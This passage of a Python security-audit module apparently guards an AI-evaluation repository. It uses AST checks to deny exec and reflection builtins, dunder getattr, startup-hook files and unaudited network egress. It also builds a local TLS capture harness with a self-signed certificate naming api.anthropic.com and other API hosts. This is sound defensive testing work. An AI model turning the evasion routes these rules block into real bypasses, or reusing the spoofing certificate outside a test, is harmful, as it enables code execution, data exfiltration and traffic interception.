                # Also resolve comprehension generator iterable if it's a literal/var sequence!
                for gen in node.generators:
                    seq = _resolve_seq_of_strings(gen.iter, str_env, seq_env)
                    if seq:
                        for item_set in seq:
                            kvals |= item_set
                _check_training_key_value(rel_posix, node.lineno, kvals, node.value, findings)

            # 4. Subscript assignment `body[key] = val`
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Subscript):
                        kvals, _ = _resolve_str_values(tgt.slice, str_env)
                        _check_training_key_value(rel_posix, node.lineno, kvals, node.value, findings)

            # 4b. Forbidden reflection dunder attribute access & sys.modules access
            if isinstance(node, ast.Attribute):
                if node.attr in FORBIDDEN_REFLECTION_DUNDERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden reflection dunder attribute .{node.attr}"
                    )
                if (
                    node.attr == "modules"
                    and isinstance(node.value, ast.Name)
                    and (node.value.id == "sys" or alias_env.get(node.value.id) == "sys")
                    and rel_posix not in ALLOWED_SYS_MODULES_FILES
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden sys.modules access"
                    )

            # 5. Calls: reflection, dict builders, forbidden attributes, file writes
            if isinstance(node, ast.Call):
                fn = node.func
                # Audit importlib calls in the 3 allowlisted eval files
                if isinstance(fn, ast.Attribute) and fn.attr == "import_module":
                    arg_vals, arg_dyn = (
                        _resolve_str_values(node.args[0], str_env) if node.args else (set(), True)
                    )
                    if not (
                        rel_posix == "evals/tranche/adversarial_eval.py"
                        and not arg_dyn
                        and arg_vals == {"evals.tranche.adversarial_corpus_loader"}
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted importlib.import_module({arg_vals!r})"
                        )
                if isinstance(fn, ast.Attribute) and fn.attr == "spec_from_file_location":
                    arg_vals, arg_dyn = (
                        _resolve_str_values(node.args[0], str_env) if node.args else (set(), True)
                    )
                    if not (
                        rel_posix in ("evals/tranche/honesty.py", "evals/tranche/run_tranche.py")
                        and not arg_dyn
                        and arg_vals == {"corpus_harness_seam"}
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted spec_from_file_location({arg_vals!r})"
                        )
                # Unconditional reflection/code-exec ban
                if isinstance(fn, ast.Name):
                    effective = alias_env.get(fn.id, fn.id)
                    if fn.id in FORBIDDEN_BUILTINS or effective in FORBIDDEN_BUILTINS:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden reflection/exec builtin {fn.id}()"
                        )
                    if fn.id == "vars" or effective == "vars":
                        site = (rel_posix, func_node.name if func_node else "<module>")
                        if site not in ALLOWED_VARS_SITES:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden vars() call outside audited sites"
                            )
                    if fn.id == "getattr" or effective == "getattr":
                        if len(node.args) < 2:
                            findings.append(f"{rel_posix}:L{node.lineno}: malformed getattr()")
                        else:
                            obj_node, attr_node = node.args[0], node.args[1]
                            attr_vals, attr_dyn = _resolve_str_values(attr_node, str_env)
                            if attr_dyn or not attr_vals:
                                # Fail closed on dynamic/unresolvable getattr!
                                obj_is_mod = (
                                    isinstance(obj_node, ast.Name)
                                    and obj_node.id in local_mod_aliases
                                )
                                if obj_is_mod or rel_posix not in ALLOWED_DYNAMIC_GETATTR_FILES:
                                    findings.append(
                                        f"{rel_posix}:L{node.lineno}: unresolvable/dynamic getattr() refused"
                                    )
                            else:
                                for av in attr_vals:
                                    if av in FORBIDDEN_GETATTR_NAMES:
                                        findings.append(
                                            f"{rel_posix}:L{node.lineno}: forbidden getattr(..., {av!r})"
                                        )
                                    elif av.startswith("__") and av.endswith("__"):
                                        if (rel_posix, av) not in ALLOWED_DUNDER_GETATTR_SITES:
                                            findings.append(
                                                f"{rel_posix}:L{node.lineno}: forbidden dunder getattr(..., {av!r})"
                                            )
                                    elif isinstance(obj_node, ast.Name) and obj_node.id in local_mod_aliases:
                                        # Allow only audited `getattr(os, "O_NONBLOCK", 0)`
                                        if not (rel_posix == "packages/spine/store/anchor.py" and av == "O_NONBLOCK"):
                                            findings.append(
                                                f"{rel_posix}:L{node.lineno}: forbidden module getattr({obj_node.id}, {av!r})"
                                            )

                    # dict(store=True), dict(zip(keys, vals))
                    if fn.id == "dict":
                        for kw in node.keywords:
                            if kw.arg:
                                _check_training_key_value(rel_posix, node.lineno, {kw.arg}, kw.value, findings)
                        if (
                            len(node.args) == 1
                            and isinstance(node.args[0], ast.Call)
                            and isinstance(node.args[0].func, ast.Name)
                            and node.args[0].func.id == "zip"
                            and len(node.args[0].args) >= 2
                        ):
                            kseq = _resolve_seq_of_strings(node.args[0].args[0], str_env, seq_env)
                            v_arg = node.args[0].args[1]
                            v_elts = v_arg.elts if isinstance(v_arg, (ast.List, ast.Tuple)) else None
                            if kseq:
                                for idx_z, kset in enumerate(kseq):
                                    vnode = v_elts[idx_z] if (v_elts and idx_z < len(v_elts)) else ast.Constant(True)
                                    _check_training_key_value(rel_posix, node.lineno, kset, vnode, findings)

                # dict.fromkeys(keys, val)
                if (
                    isinstance(fn, ast.Attribute)
                    and fn.attr == "fromkeys"
                    and isinstance(fn.value, ast.Name)
                    and fn.value.id == "dict"
                    and len(node.args) >= 1
                ):
                    kseq = _resolve_seq_of_strings(node.args[0], str_env, seq_env)
                    vnode = node.args[1] if len(node.args) >= 2 else ast.Constant(None)
                    if kseq:
                        for kset in kseq:
                            _check_training_key_value(rel_posix, node.lineno, kset, vnode, findings)

                # Forbid evals accessing `client.stream_call`
                if (
                    isinstance(fn, ast.Attribute)
                    and fn.attr == "stream_call"
                    and rel_posix != "packages/spine/understand/provider.py"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden call to .stream_call()"
                    )

                # Forbid `evals/tranche/adversarial_eval.py` opening HTTPConnection/HTTPSConnection
                if (
                    rel_posix == "evals/tranche/adversarial_eval.py"
                    and isinstance(fn, ast.Attribute)
                    and fn.attr in ("HTTPConnection", "HTTPSConnection")
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: adversarial_eval.py may not construct {fn.attr}"
                    )

                # Track file-write calls for Invariant D
                if tree_kind == "packages":
                    is_write, path_arg, wkind = _classify_file_write_call(
                        node, str_env, alias_env, expr_env
                    )
                    if is_write:
                        writes_found.append((node, path_arg, wkind, func_node))

            for child in ast.iter_child_nodes(node):
                _walk_own(child)

        for stmt in stmts:
            _walk_own(stmt)
        return writes_found

    all_writes = _scan_scope(
        tree.body, None, mod_str_env, mod_seq_env, mod_alias_env, module_alias_names
    )

    # ── Pass C: Invariant D — Person-Data Export Guard ──
    if tree_kind == "packages" and person_tables_referenced and all_writes:
        for write_call, path_arg, wkind, enclosing_func in all_writes:
            # Audited exception 1: `packages/spine/proof/export.py::write_export`
            if (
                rel_posix == "packages/spine/proof/export.py"
                and enclosing_func is not None
                and enclosing_func.name == "write_export"
                and wkind == "open"
            ):
                continue
            # Audited exception 2: zero-arg `with tempfile.TemporaryDirectory() as d:`
            # in audited functions of `worker.py` and `store/anchor.py`!
            if _is_audited_ephemeral_tempdir_write(rel_posix, enclosing_func, write_call, path_arg):
                continue
            findings.append(
                f"{rel_posix}:L{write_call.lineno}: Invariant D — file write ({wkind}) "
                f"in module referencing person-data tables {sorted(person_tables_referenced)}"
            )

    return findings


# ---------------------------------------------------------------------------
# 5. Dedicated Fail-Closed AST Audits for All 5 Audited Non-Model Egress Seams
# ---------------------------------------------------------------------------

def audit_canary62_source(source_text: str, rel_posix: str = "evals/tranche/canary62.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="evals", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    reachable_fn: ast.FunctionDef | None = None
    for node in tree.body:
        if isinstance(node, ast.FunctionDef) and node.name == "_reachable":
            reachable_fn = node

    if reachable_fn is None:
        findings.append(f"{rel_posix}: missing _reachable() function")
        return findings

    # Ensure NO urllib.request calls exist outside `_reachable`.
    reachable_nodes = set(ast.walk(reachable_fn))
    for node in ast.walk(tree):
        if node in reachable_nodes:
            continue
        if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Attribute):
            if (
                isinstance(node.value.value, ast.Name)
                and node.value.value.id == "urllib"
                and node.value.attr == "request"
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: urllib.request used outside _reachable()"
                )

    # Inside `_reachable`: exact single GET Request to https://api.fireworks.ai/inference/v1/models
    # and NO mutation of `req` (e.g., req.full_url = ..., req.data = ..., req.method = ...).
    req_calls: list[ast.Call] = []
    urlopen_calls: list[ast.Call] = []
    req_var_names: set[str] = set()
    str_env, _, _ = _build_scope_envs(reachable_fn.body)

    for node in ast.walk(reachable_fn):
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Call):
            if ast.unparse(node.value.func) == "urllib.request.Request":
                for t in node.targets:
                    if isinstance(t, ast.Name):
                        req_var_names.add(t.id)
        if isinstance(node, ast.Call):
            fn_src = ast.unparse(node.func)
            if fn_src == "urllib.request.Request":
                req_calls.append(node)
            elif fn_src == "urllib.request.urlopen":
                urlopen_calls.append(node)

    if len(req_calls) != 1 or len(urlopen_calls) != 1:
        findings.append(
            f"{rel_posix}: _reachable must contain exactly 1 Request and 1 urlopen call"
        )
        return findings

    rc = req_calls[0]
    url_vals, url_dyn = _resolve_str_values(rc.args[0], str_env) if rc.args else (set(), True)
    if url_dyn or url_vals != {"https://api.fireworks.ai/inference/v1/models"}:
        findings.append(
            f"{rel_posix}:L{rc.lineno}: _reachable Request URL must be exact fireworks /models literal, got {url_vals!r}"
        )
    if len(rc.args) > 1:
        findings.append(f"{rel_posix}:L{rc.lineno}: _reachable Request must not pass positional data/body")
    for kw in rc.keywords:
        if kw.arg == "data" and not (isinstance(kw.value, ast.Constant) and kw.value.value is None):
            findings.append(f"{rel_posix}:L{rc.lineno}: _reachable Request must not pass data=")
        elif kw.arg == "method":
            mvals, mdyn = _resolve_str_values(kw.value, str_env)
            if mdyn or mvals != {"GET"}:
                findings.append(f"{rel_posix}:L{rc.lineno}: _reachable Request method must be GET")
        elif kw.arg not in ("headers", "data", "method"):
            findings.append(f"{rel_posix}:L{rc.lineno}: unallowlisted Request kwarg {kw.arg!r}")

    # Refuse ANY attribute mutation or method call on `req` after construction!
    for node in ast.walk(reachable_fn):
        if isinstance(node, ast.Assign):
            for t in node.targets:
                if isinstance(t, ast.Attribute) and isinstance(t.value, ast.Name) and t.value.id in req_var_names:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden mutation of Request attribute .{t.attr}"
                    )
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id in req_var_names:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden method call on Request object .{node.func.attr}()"
                )

    uc = urlopen_calls[0]
    if not (uc.args and isinstance(uc.args[0], ast.Name) and uc.args[0].id in req_var_names):
        findings.append(f"{rel_posix}:L{uc.lineno}: urlopen must pass the audited Request variable")

    # Audit subprocess.run calls in canary62.py
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and ast.unparse(node.func) == "subprocess.run":
            if not (
                node.args
                and isinstance(node.args[0], ast.List)
                and len(node.args[0].elts) == 2
                and isinstance(node.args[0].elts[0], ast.Constant)
                and node.args[0].elts[0].value == "bash"
                and "run62.sh" in ast.unparse(node.args[0].elts[1])
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted subprocess.run in canary62.py"
                )
    return findings


def audit_alert_port_source(source_text: str, rel_posix: str = "packages/spine/operations/alert_port.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    socket_calls = 0
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id == "socket":
                if node.func.attr != "socket":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden socket.{node.func.attr}() in alert_port.py"
                    )
                    continue
                socket_calls += 1
                if (
                    len(node.args) != 2
                    or node.keywords
                    or ast.unparse(node.args[0]) != "socket.AF_UNIX"
                    or ast.unparse(node.args[1]) != "socket.SOCK_STREAM"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: alert_port.py must only call socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)"
                    )
        # Forbid rebinding `socket` module to an alias
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Name) and node.value.id == "socket":
            findings.append(f"{rel_posix}:L{node.lineno}: forbidden aliasing of socket module")
    if socket_calls == 0:
        findings.append(f"{rel_posix}: expected audited socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)")
    return findings


def audit_wire_transport_source(source_text: str, rel_posix: str = "packages/spine/notify/wire_transport.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    loopback_defs: list[str] = []
    for stmt in tree.body:
        if isinstance(stmt, ast.Assign):
            for t in stmt.targets:
                if isinstance(t, ast.Name) and t.id == "LOOPBACK":
                    if isinstance(stmt.value, ast.Constant) and stmt.value.value == "127.0.0.1":
                        loopback_defs.append("127.0.0.1")
                    else:
                        findings.append(f"{rel_posix}:L{stmt.lineno}: LOOPBACK must be literal '127.0.0.1'")
    if loopback_defs != ["127.0.0.1"]:
        findings.append(f"{rel_posix}: LOOPBACK must be defined exactly once as '127.0.0.1'")

    # Ensure LOOPBACK is never rebound anywhere else in the module
    rebinds = sum(
        1 for n in ast.walk(tree)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Store) and n.id == "LOOPBACK"
    )
    if rebinds != 1:
        findings.append(f"{rel_posix}: LOOPBACK must never be reassigned")

    connect_calls = 0
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if isinstance(node.func.value, ast.Name) and node.func.value.id == "socket":
                if node.func.attr != "socket":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden socket.{node.func.attr}() in wire_transport.py"
                    )
                elif (
                    len(node.args) != 2
                    or node.keywords
                    or ast.unparse(node.args[0]) != "socket.AF_INET"
                    or ast.unparse(node.args[1]) != "socket.SOCK_STREAM"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: wire_transport.py must only call socket.socket(socket.AF_INET, socket.SOCK_STREAM)"
                    )
            if node.func.attr in ("connect", "connect_ex", "sendto", "sendmsg"):
                if node.func.attr != "connect":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden socket.{node.func.attr}() in wire_transport.py"
                    )
                    continue
                connect_calls += 1
                if not (
                    len(node.args) == 1
                    and isinstance(node.args[0], ast.Tuple)
                    and len(node.args[0].elts) == 2
                    and isinstance(node.args[0].elts[0], ast.Name)
                    and node.args[0].elts[0].id == "LOOPBACK"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: wire_transport connect() must target (LOOPBACK, port) only"
                    )
    if connect_calls != 1:
        findings.append(f"{rel_posix}: expected exactly 1 audited LOOPBACK connect() call, found {connect_calls}")
    return findings


def audit_oidc_and_session_source(
    oidc_source: str,
    session_source: str,
    *,
    oidc_path: str = "packages/spine/api/oidc.py",
    session_path: str = "packages/spine/api/session.py",
) -> list[str]:
    findings = scan_python_source(oidc_source, oidc_path, tree_kind="packages", forbid_test_imports=True)
    findings.extend(scan_python_source(session_source, session_path, tree_kind="packages", forbid_test_imports=True))

    try:
        oidc_tree = ast.parse(oidc_source, filename=oidc_path)
        sess_tree = ast.parse(session_source, filename=session_path)
    except SyntaxError:
        return findings

    # 1. Audit oidc.py: ONLY _fetch may invoke urllib.request.Request / _OPENER.open,
    #    and _fetch MUST call _assert_reachable(url) first; NO urllib.request.urlopen!
    fetch_fn: ast.FunctionDef | None = None
    allowed_fetch_callers = {"discover", "exchange_code", "fetch_jwks"}
    func_map: dict[str, ast.FunctionDef] = {}
    for stmt in oidc_tree.body:
        if isinstance(stmt, ast.FunctionDef):
            func_map[stmt.name] = stmt
            if stmt.name == "_fetch":
                fetch_fn = stmt

    if fetch_fn is None:
        findings.append(f"{oidc_path}: missing _fetch()")
    else:
        # First non-docstring statement of _fetch must be `_assert_reachable(url)`
        body_stmts = [
            s for i, s in enumerate(fetch_fn.body) if not _is_docstring_expr(s, i)
        ]
        if not (
            body_stmts
            and isinstance(body_stmts[0], ast.Expr)
            and isinstance(body_stmts[0].value, ast.Call)
            and ast.unparse(body_stmts[0].value) == "_assert_reachable(url)"
        ):
            findings.append(f"{oidc_path}: _fetch() must call _assert_reachable(url) as its first statement")

        # Verify `url` is never reassigned inside _fetch
        if any(
            isinstance(n, ast.Name) and isinstance(n.ctx, ast.Store) and n.id == "url"
            for n in ast.walk(fetch_fn)
        ):
            findings.append(f"{oidc_path}: _fetch() must not reassign url after _assert_reachable(url)")

        fetch_nodes = set(ast.walk(fetch_fn))
        for node in ast.walk(oidc_tree):
            if isinstance(node, ast.Call):
                fn_src = ast.unparse(node.func)
                if fn_src == "urllib.request.urlopen":
                    findings.append(f"{oidc_path}:L{node.lineno}: forbidden urllib.request.urlopen (must use no-redirect _OPENER)")
                if fn_src in ("urllib.request.Request", "_OPENER.open") and node not in fetch_nodes:
                    findings.append(f"{oidc_path}:L{node.lineno}: {fn_src} used outside _fetch()")
                if isinstance(node.func, ast.Name) and node.func.id == "_fetch":
                    # Check enclosing function
                    enclosing = next(
                        (nm for nm, fn in func_map.items() if any(sub is node for sub in ast.walk(fn))),
                        None,
                    )
                    if enclosing not in allowed_fetch_callers:
                        findings.append(f"{oidc_path}:L{node.lineno}: _fetch() called from unallowlisted function {enclosing!r}")

    # 2. Audit session.py: every oidc.discover / exchange_code / fetch_jwks call must use
    #    prov = oidc.provider() and doc = oidc.discover(prov.issuer) (NEVER arbitrary URL/dict)!
    for stmt in sess_tree.body:
        if not isinstance(stmt, (ast.FunctionDef, ast.AsyncFunctionDef)):
            continue
        prov_vars: set[str] = set()
        doc_vars: set[str] = set()
        for node in ast.walk(stmt):
            if isinstance(node, ast.Assign) and isinstance(node.value, ast.Call):
                fsrc = ast.unparse(node.value.func)
                if fsrc == "oidc.provider":
                    for t in node.targets:
                        if isinstance(t, ast.Name):
                            prov_vars.add(t.id)
                elif fsrc == "oidc.discover":
                    for t in node.targets:
                        if isinstance(t, ast.Name):
                            doc_vars.add(t.id)

        # Refuse any mutation of doc_vars (e.g. `doc["token_endpoint"] = ...`) or rebinding
        for node in ast.walk(stmt):
            if isinstance(node, ast.Assign):
                for t in node.targets:
                    if isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name) and t.value.id in doc_vars:
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden mutation of OIDC discovery doc {t.value.id!r}"
                        )
                    if isinstance(t, ast.Name) and t.id in doc_vars and not (
                        isinstance(node.value, ast.Call) and ast.unparse(node.value.func) == "oidc.discover"
                    ):
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden rebinding of OIDC discovery doc {t.id!r}"
                        )

        for node in ast.walk(stmt):
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                if isinstance(node.func.value, ast.Name) and node.func.value.id == "oidc":
                    attr = node.func.attr
                    if attr in ("_fetch", "_OPENER"):
                        findings.append(f"{session_path}:L{node.lineno}: forbidden direct call oidc.{attr}")
                    elif attr == "discover":
                        if not (
                            len(node.args) == 1
                            and isinstance(node.args[0], ast.Attribute)
                            and isinstance(node.args[0].value, ast.Name)
                            and node.args[0].value.id in prov_vars
                            and node.args[0].attr == "issuer"
                        ):
                            findings.append(
                                f"{session_path}:L{node.lineno}: oidc.discover() must pass prov.issuer from oidc.provider()"
                            )
                    elif attr in ("exchange_code", "fetch_jwks", "authorization_url"):
                        if not (
                            node.args
                            and isinstance(node.args[0], ast.Name)
                            and node.args[0].id in doc_vars
                        ):
                            findings.append(
                                f"{session_path}:L{node.lineno}: oidc.{attr}() must pass unmodified doc from oidc.discover(prov.issuer)"
                            )
    return findings


def audit_tsa_source(source_text: str, rel_posix: str = "packages/spine/proof/tsa.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    expected_authorities = (
        ("digicert", "http://timestamp.digicert.com"),
        ("sectigo", "https://timestamp.sectigo.com"),
    )
    auth_ok = False
    stamp_fn: ast.FunctionDef | None = None
    main_if: ast.If | None = None

    for stmt in tree.body:
        if isinstance(stmt, (ast.Assign, ast.AnnAssign)):
            tname = (
                stmt.target.id if isinstance(stmt, ast.AnnAssign) and isinstance(stmt.target, ast.Name)
                else (stmt.targets[0].id if isinstance(stmt, ast.Assign) and len(stmt.targets) == 1 and isinstance(stmt.targets[0], ast.Name) else None)
            )
            if tname == "AUTHORITIES" and stmt.value is not None:
                try:
                    val = ast.literal_eval(stmt.value)
                    if val == expected_authorities:
                        auth_ok = True
                    else:
                        findings.append(f"{rel_posix}:L{stmt.lineno}: AUTHORITIES drifted to {val!r}")
                except Exception:
                    findings.append(f"{rel_posix}:L{stmt.lineno}: AUTHORITIES must be a static literal tuple")
        elif isinstance(stmt, ast.FunctionDef) and stmt.name == "stamp":
            stamp_fn = stmt
        elif isinstance(stmt, ast.If) and ast.unparse(stmt.test) == "__name__ == '__main__'":
            main_if = stmt

    if not auth_ok:
        findings.append(f"{rel_posix}: missing exact constant AUTHORITIES pair")
    if stamp_fn is None:
        findings.append(f"{rel_posix}: missing stamp() function")
        return findings

    stamp_nodes = set(ast.walk(stamp_fn))
    main_nodes = set(ast.walk(main_if)) if main_if is not None else set()

    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            fsrc = ast.unparse(node.func)
            if fsrc in ("urllib.request.Request", "urllib.request.urlopen") and node not in stamp_nodes:
                findings.append(f"{rel_posix}:L{node.lineno}: {fsrc} used outside stamp()")
            if isinstance(node.func, ast.Name) and node.func.id == "stamp":
                if node not in main_nodes:
                    findings.append(f"{rel_posix}:L{node.lineno}: stamp() called outside __main__")
                elif not (node.args and isinstance(node.args[0], ast.Name) and node.args[0].id == "endpoint"):
                    findings.append(f"{rel_posix}:L{node.lineno}: stamp() must pass endpoint from AUTHORITIES loop")
            if fsrc == "subprocess.run":
                if not (
                    node.args
                    and isinstance(node.args[0], ast.List)
                    and len(node.args[0].elts) >= 2
                    and isinstance(node.args[0].elts[0], ast.Name)
                    and node.args[0].elts[0].id == "OPENSSL"
                    and isinstance(node.args[0].elts[1], ast.Constant)
                    and node.args[0].elts[1].value in ("ts", "cms")
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted subprocess.run in proof/tsa.py"
                    )

    # Verify stamp() only POSTs tsq.read_bytes() with application/timestamp-query
    req_calls = [
        n for n in ast.walk(stamp_fn)
        if isinstance(n, ast.Call) and ast.unparse(n.func) == "urllib.request.Request"
    ]
    if len(req_calls) != 1:
        findings.append(f"{rel_posix}: stamp() must contain exactly 1 urllib.request.Request call")
    else:
        rc = req_calls[0]
        data_kw = next((kw.value for kw in rc.keywords if kw.arg == "data"), None)
        hdr_kw = next((kw.value for kw in rc.keywords if kw.arg == "headers"), None)
        if data_kw is None or ast.unparse(data_kw) != "tsq.read_bytes()":
            findings.append(f"{rel_posix}: stamp() Request data must be tsq.read_bytes()")
        if hdr_kw is None or ast.unparse(hdr_kw) != "{'Content-Type': 'application/timestamp-query'}":
            findings.append(f"{rel_posix}: stamp() Request headers must be application/timestamp-query only")

    return findings


def scan_packages_tree(root: pathlib.Path = REPO_ROOT) -> list[str]:
    findings: list[str] = []
    # Also forbid unexpected .pth / sitecustomize.py / usercustomize.py inside packages/
    pkg_dir = root / "packages"
    for bad in sorted(pkg_dir.rglob("*")):
        if not bad.is_file() or "__pycache__" in bad.parts:
            continue
        rel = bad.relative_to(root)
        if rel.parts[:3] == ("packages", "spine", "tests"):
            continue
        if bad.suffix == ".pth" or bad.name in ("sitecustomize.py", "usercustomize.py"):
            findings.append(f"{rel.as_posix()}: forbidden startup hook file inside packages/")

    for path in iter_shipped_packages_python(root):
        rel_posix = path.relative_to(root).as_posix()
        findings.extend(
            scan_python_source(
                path.read_text(encoding="utf-8"),
                rel_posix,
                tree_kind="packages",
                forbid_test_imports=True,
            )
        )
    return findings


def scan_evals_tree(root: pathlib.Path = REPO_ROOT) -> list[str]:
    findings: list[str] = []
    for path in iter_evals_python(root):
        rel_posix = path.relative_to(root).as_posix()
        findings.extend(
            scan_python_source(
                path.read_text(encoding="utf-8"),
                rel_posix,
                tree_kind="evals",
                forbid_test_imports=True,
            )
        )
    run_evals_path = root / "evals" / "run_evals.py"
    if run_evals_path.exists():
        findings.extend(scan_run_evals_gates(run_evals_path.read_text(encoding="utf-8")))
    run62_path = root / "evals" / "tranche" / "run62.sh"
    if run62_path.exists():
        findings.extend(scan_run62_sh(run62_path.read_text(encoding="utf-8")))
    return findings


# ---------------------------------------------------------------------------
# 6. Real Local TLS Wire-Capture Harness (Exercises Production tls=True!)
# ---------------------------------------------------------------------------

def _generate_ephemeral_tls_cert(tmpdir: pathlib.Path) -> tuple[pathlib.Path, pathlib.Path]:
    cert_path = tmpdir / "server.crt"
    key_path = tmpdir / "server.key"
    cfg_path = tmpdir / "openssl.cnf"
    cfg_path.write_text(
        "[req]\n"
        "distinguished_name = dn\n"
        "x509_extensions = v3_req\n"
        "prompt = no\n"
        "[dn]\n"
        "CN = api.anthropic.com\n"
        "[v3_req]\n"
        "subjectAltName = DNS:api.anthropic.com,DNS:api.fireworks.ai,DNS:api.moonshot.ai,IP:127.0.0.1\n",
        encoding="utf-8",
    )
    subprocess.run(
        [
            "openssl", "req", "-x509", "-newkey", "rsa:2048",
            "-keyout", str(key_path), "-out", str(cert_path),
            "-days", "1", "-nodes", "-config", str(cfg_path),
        ],
        check=True,
        capture_output=True,
    )
    return cert_path, key_path


@contextmanager
def _local_tls_wire_capture(wire_kind: str):
    """In-process real TLS 1.2/1.3 wire capture over `socket.socketpair()`.

    Exercises REAL `http.client.HTTPSConnection` + REAL `ssl.SSLContext`
    handshake, SAN verification (`api.anthropic.com` / `api.fireworks.ai` /
    `api.moonshot.ai`), encrypted HTTP/1.1 POST framing, and SSE response
    streaming — with ZERO TCP port binds (works identically inside strict
    sandboxes and CI).
    """
    captured: list[dict] = []
    threads: list[threading.Thread] = []
    with tempfile.TemporaryDirectory() as td:
        cert_path, key_path = _generate_ephemeral_tls_cert(pathlib.Path(td))
        server_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        server_ctx.load_cert_chain(certfile=str(cert_path), keyfile=str(key_path))
        client_ctx = ssl.create_default_context(cafile=str(cert_path))

        def _handle(raw_server_sock: socket.socket) -> None:
            with raw_server_sock:
                with server_ctx.wrap_socket(raw_server_sock, server_side=True) as tls_conn:
                    tls_conn.settimeout(5.0)
                    buf = bytearray()
                    while b"\r\n\r\n" not in buf:
                        chunk = tls_conn.recv(65536)
                        if not chunk:
                            return
                        buf.extend(chunk)
                    head_raw, _, body_rest = buf.partition(b"\r\n\r\n")
                    head_lines = head_raw.decode("iso-8859-1").split("\r\n")
                    method, path, _ver = head_lines[0].split(" ", 2)
                    headers: dict[str, str] = {}
                    for ln in head_lines[1:]:
                        k, _, v = ln.partition(":")
                        headers[k.strip().lower()] = v.strip()
                    clen = int(headers.get("content-length", "0"))
                    body_buf = bytearray(body_rest)
                    while len(body_buf) < clen:
                        chunk = tls_conn.recv(65536)
                        if not chunk:
                            break
                        body_buf.extend(chunk)
                    body_json = json.loads(bytes(body_buf[:clen]).decode("utf-8"))
                    captured.append({
                        "method": method,
                        "path": path,
                        "headers": headers,
                        "body": body_json,
                        "tls_version": tls_conn.version(),
                    })
                    if wire_kind == "anthropic":
                        sse = (
                            'data: {"type":"message_start","message":{"model":"claude-fictional","usage":{"input_tokens":11,"output_tokens":1}}}\n\n'
                            'data: {"type":"content_block_delta","delta":{"type":"text_delta","text":"{\\"ok\\":true}"}}\n\n'
                            'data: {"type":"message_delta","delta":{"stop_reason":"end_turn"},"usage":{"output_tokens":4}}\n\n'
                            'data: {"type":"message_stop"}\n\n'
                        ).encode("utf-8")
                    else:
                        sse = (
                            'data: {"model":"fictional-compat","choices":[{"delta":{"content":"{\\"ok\\":true}"}}]}\n\n'
                            'data: {"model":"fictional-compat","usage":{"prompt_tokens":12,"completion_tokens":5},"choices":[]}\n\n'
                            'data: [DONE]\n\n'
                        ).encode("utf-8")
                    resp = (
                        b"HTTP/1.1 200 OK\r\n"
                        b"Content-Type: text/event-stream\r\n"
                        + f"Content-Length: {len(sse)}\r\n".encode("ascii")
                        + b"Connection: close\r\n\r\n"
                        + sse
                    )
                    tls_conn.sendall(resp)

        class _UnixPairSocket(socket.socket):
            """Real `socket.socket` over AF_UNIX socketpair that ignores TCP_NODELAY."""

            def setsockopt(self, level, optname, value, *args, **kwargs):
                if level == socket.IPPROTO_TCP and optname == socket.TCP_NODELAY:
                    return None
                return super().setsockopt(level, optname, value, *args, **kwargs)

        def _make_pair(timeout=None) -> socket.socket:
            raw_client, server_sock = socket.socketpair()
            client_sock = _UnixPairSocket(
                raw_client.family, raw_client.type, raw_client.proto,
                fileno=raw_client.detach(),
            )
            if timeout is not None:
                client_sock.settimeout(timeout)
            t = threading.Thread(target=_handle, args=(server_sock,), daemon=True)
            t.start()
            threads.append(t)
            return client_sock

        try:
            yield _make_pair, client_ctx, captured
        finally:
            for t in threads:
                t.join(timeout=3.0)


# ---------------------------------------------------------------------------
# 7. Test Cases: Live Repository Verification + All 29 Round-3 Bypass Proofs
